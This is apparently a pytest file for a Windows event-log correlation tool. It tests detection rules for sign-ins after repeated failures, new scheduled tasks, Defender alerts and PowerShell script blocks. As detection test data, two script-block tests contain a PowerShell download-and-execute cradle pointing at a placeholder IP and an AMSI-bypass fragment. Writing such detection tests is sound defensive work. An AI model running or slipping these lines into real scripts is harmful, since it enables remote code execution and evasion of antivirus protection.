"""Rules for what tends to follow a break-in: a sign-in that finally works, tasks, Defender and scripts."""

from datetime import UTC, datetime, timedelta

from app.correlate import correlate
from app.models import NormalizedEvent
from app.normalize import normalize_record

START = datetime(2026, 11, 20, 8, 0, tzinfo=UTC)
SECURITY = ("Microsoft-Windows-Security-Auditing", "Security")
TASKS = ("Microsoft-Windows-TaskScheduler", "Microsoft-Windows-TaskScheduler/Operational")
DEFENDER = ("Microsoft-Windows-Windows Defender", "Microsoft-Windows-Windows Defender/Operational")
POWERSHELL = ("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational")
SUCCESS_RULE = "windows.auth.success-after-failures"


def record(number: int, seconds: float, source: tuple[str, str], event_id: int, level: int = 0, **data) -> NormalizedEvent:
    """One event, made by the real normalizer from the shape the parser delivers."""
    provider, channel = source
    moment = (START + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    return normalize_record(
        {
            "Event": {
                "System": {
                    "Provider": {"#attributes": {"Name": provider}},
                    "EventID": event_id,
                    "Level": level,
                    "Channel": channel,
                    "Computer": data.pop("computer", "LAB-PC"),
                    "EventRecordID": number,
                    "TimeCreated": {"#attributes": {"SystemTime": moment}},
                },
                "EventData": data,
            }
        }
    )


def failures(count: int, *, account="alice", address="192.0.2.9", start=0.0, step=10.0, first=1):
    return [
        record(first + index, start + index * step, SECURITY, 4625, TargetUserName=account, IpAddress=address)
        for index in range(count)
    ]


def signed_in(number: int, seconds: float, account="alice", address="192.0.2.9", **data):
    return record(number, seconds, SECURITY, 4624, TargetUserName=account, IpAddress=address, **data)


def of(rule_id: str, events):
    return [incident for incident in correlate(events) if incident.rule_id == rule_id]


# --- a sign-in after repeated failures ---------------------------------------


def test_a_sign_in_after_repeated_failures_is_one_high_incident():
    [incident] = of(SUCCESS_RULE, [*failures(5), signed_in(6, 60)])
    assert incident.severity == "critical"
    assert incident.category == "authentication"
    assert incident.title == "Successful sign-in after repeated failures: alice"
    assert incident.evidence_event_ids == ["1", "2", "3", "4", "5", "6"]
    assert "5 failed sign-ins" in incident.reasons[0]
    assert "does not prove" in incident.reasons[0]


def test_a_few_typing_errors_are_not_reported():
    assert of(SUCCESS_RULE, [*failures(4), signed_in(6, 60)]) == []


def test_a_sign_in_long_after_the_failures_is_not_linked():
    assert of(SUCCESS_RULE, [*failures(5), signed_in(6, 40 + 601)]) == []


def test_the_window_is_measured_back_from_the_sign_in():
    old = failures(3, start=0)
    recent = failures(5, start=1_000, first=10)
    [incident] = of(SUCCESS_RULE, [*old, *recent, signed_in(20, 1_100)])
    assert incident.evidence_event_ids == ["10", "11", "12", "13", "14", "20"]
    assert (incident.end - incident.start).total_seconds() <= 600


def test_later_sign_ins_do_not_repeat_the_finding():
    assert len(of(SUCCESS_RULE, [*failures(5), signed_in(6, 60), signed_in(7, 61), signed_in(8, 62)])) == 1


def test_another_account_from_another_address_is_not_linked():
    assert of(SUCCESS_RULE, [*failures(5), signed_in(6, 60, account="bob", address="192.0.2.77")]) == []


def test_spraying_that_finds_one_password_is_linked_by_address():
    names = ["alice", "bob", "carol", "dave", "erin"]
    spray = [failures(1, account=name, start=index * 5, first=index + 1)[0] for index, name in enumerate(names)]
    [incident] = of(SUCCESS_RULE, [*spray, signed_in(9, 60, account="frank")])
    assert incident.title == "Successful sign-in after failures from one source: frank"
    assert "5 distinct accounts" in incident.reasons[0]


def test_the_same_evidence_is_reported_once():
    """The same account from the same address matches by account and by address."""
    assert len(of(SUCCESS_RULE, [*failures(6), signed_in(9, 90)])) == 1


def test_local_and_unknown_addresses_never_link_accounts():
    for address in ("-", "", "127.0.0.1", "::1"):
        spray = [
            failures(1, account=f"user{index}", address=address, start=index, first=index + 1)[0] for index in range(6)
        ]
        assert of(SUCCESS_RULE, [*spray, signed_in(9, 60, account="frank", address=address)]) == []


def test_failed_sign_ins_keep_their_own_incidents():
    rules = {incident.rule_id for incident in correlate([*failures(5), signed_in(6, 60)])}
    assert {SUCCESS_RULE, "windows.auth.failed-logon"} <= rules


# --- scheduled tasks ---------------------------------------------------------


def test_a_new_task_is_one_incident_across_both_logs():
    events = [
        record(1, 0, SECURITY, 4698, TaskName="\\Updater", TaskContent="<Task/>", SubjectUserName="admin"),
        record(2, 1, TASKS, 106, 4, TaskName="\\Updater", UserContext="LAB\\admin"),
    ]
    [incident] = of("windows.task.registered", events)
    assert incident.title == "Scheduled task registered: \\Updater"
    assert incident.severity == "warning"
    assert incident.category == "security"
    assert incident.original_count == 2
    assert [event.summary for event in events] == ["Scheduled task registered: \\Updater"] * 2


def test_a_task_in_the_windows_folder_is_informational():
    [incident] = of("windows.task.registered", [record(1, 0, TASKS, 106, 4, TaskName="\\Microsoft\\Windows\\Defrag\\X")])
    assert incident.severity == "info"
    assert "does not prove" in incident.reasons[0]


def test_other_task_events_are_ignored():
    assert of("windows.task.registered", [record(1, 0, TASKS, 200, 4, TaskName="\\Updater")]) == []


# --- Microsoft Defender ------------------------------------------------------


def test_a_detection_and_its_action_are_one_incident():
    threat = {"Threat Name": "Trojan:Win32/Example", "Path": "file:_C:\\Temp\\x.exe"}
    events = [record(1, 0, DEFENDER, 1116, 3, **threat), record(2, 5, DEFENDER, 1117, 4, **threat)]
    [incident] = of("windows.defender.detection", events)
    assert incident.title == "Defender detected Trojan:Win32/Example"
    assert incident.severity == "error"
    assert incident.category == "security"
    assert "action was recorded" in incident.reasons[0]
    assert events[0].summary == "Defender detected Trojan:Win32/Example"


def test_a_failed_action_is_critical():
    threat = {"Threat Name": "Trojan:Win32/Example"}
    [incident] = of(
        "windows.defender.detection",
        [record(1, 0, DEFENDER, 1116, 3, **threat), record(2, 5, DEFENDER, 1119, 2, **threat)],
    )
    assert incident.severity == "critical"
    assert "failed" in incident.reasons[0]


def test_switched_off_protection_is_reported():
    for event_id in (5001, 5010, 5012):
        [incident] = of("windows.defender.disabled", [record(1, 0, DEFENDER, event_id, 4)])
        assert incident.severity == "error"
        assert "another antivirus" in incident.reasons[0]


# --- PowerShell --------------------------------------------------------------


def script(number: int, text: str, level: int = 5):
    return record(number, number, POWERSHELL, 4104, level, ScriptBlockText=text, ScriptBlockId=f"id-{number}")


def test_script_blocks_with_known_attack_techniques_are_reported_with_the_reason():
    [incident] = of(
        "windows.powershell.suspicious-script",
        [script(1, "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a.ps1')")],
    )
    assert incident.severity == "error"
    assert "downloads" in incident.reasons[0]
    assert "192.0.2.1" not in " ".join([incident.title, *incident.reasons])


def test_scripts_that_powershell_marked_itself_are_reported():
    [incident] = of("windows.powershell.suspicious-script", [script(1, "Get-Something", level=3)])
    assert "PowerShell itself" in incident.reasons[0]


def test_ordinary_scripts_are_not_reported():
    ordinary = ["Get-Process | Sort-Object CPU", "function prompt { 'PS> ' }", "Invoke-WebRequest https://example.com -OutFile a.zip"]
    assert correlate([script(index + 1, text) for index, text in enumerate(ordinary)]) == []


def test_one_suspicious_script_does_not_mark_its_neighbours():
    events = [script(1, "Get-Process"), script(2, "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"), script(3, "Get-Date")]
    [incident] = of("windows.powershell.suspicious-script", events)
    assert incident.evidence_event_ids == ["2"]


def test_rules_need_their_own_provider_and_channel():
    strangers = [
        record(1, 0, ("Contoso", "Security"), 4698, TaskName="\\X"),
        record(2, 0, ("Contoso", DEFENDER[1]), 5001),
        record(3, 0, ("Contoso", POWERSHELL[1]), 4104, 3, ScriptBlockText="amsiutils"),
    ]
    assert {incident.rule_id for incident in correlate(strangers)} == {"windows.generic.attention"}


def test_sign_ins_have_a_readable_summary():
    assert signed_in(1, 0).summary == "Successful sign-in for alice"
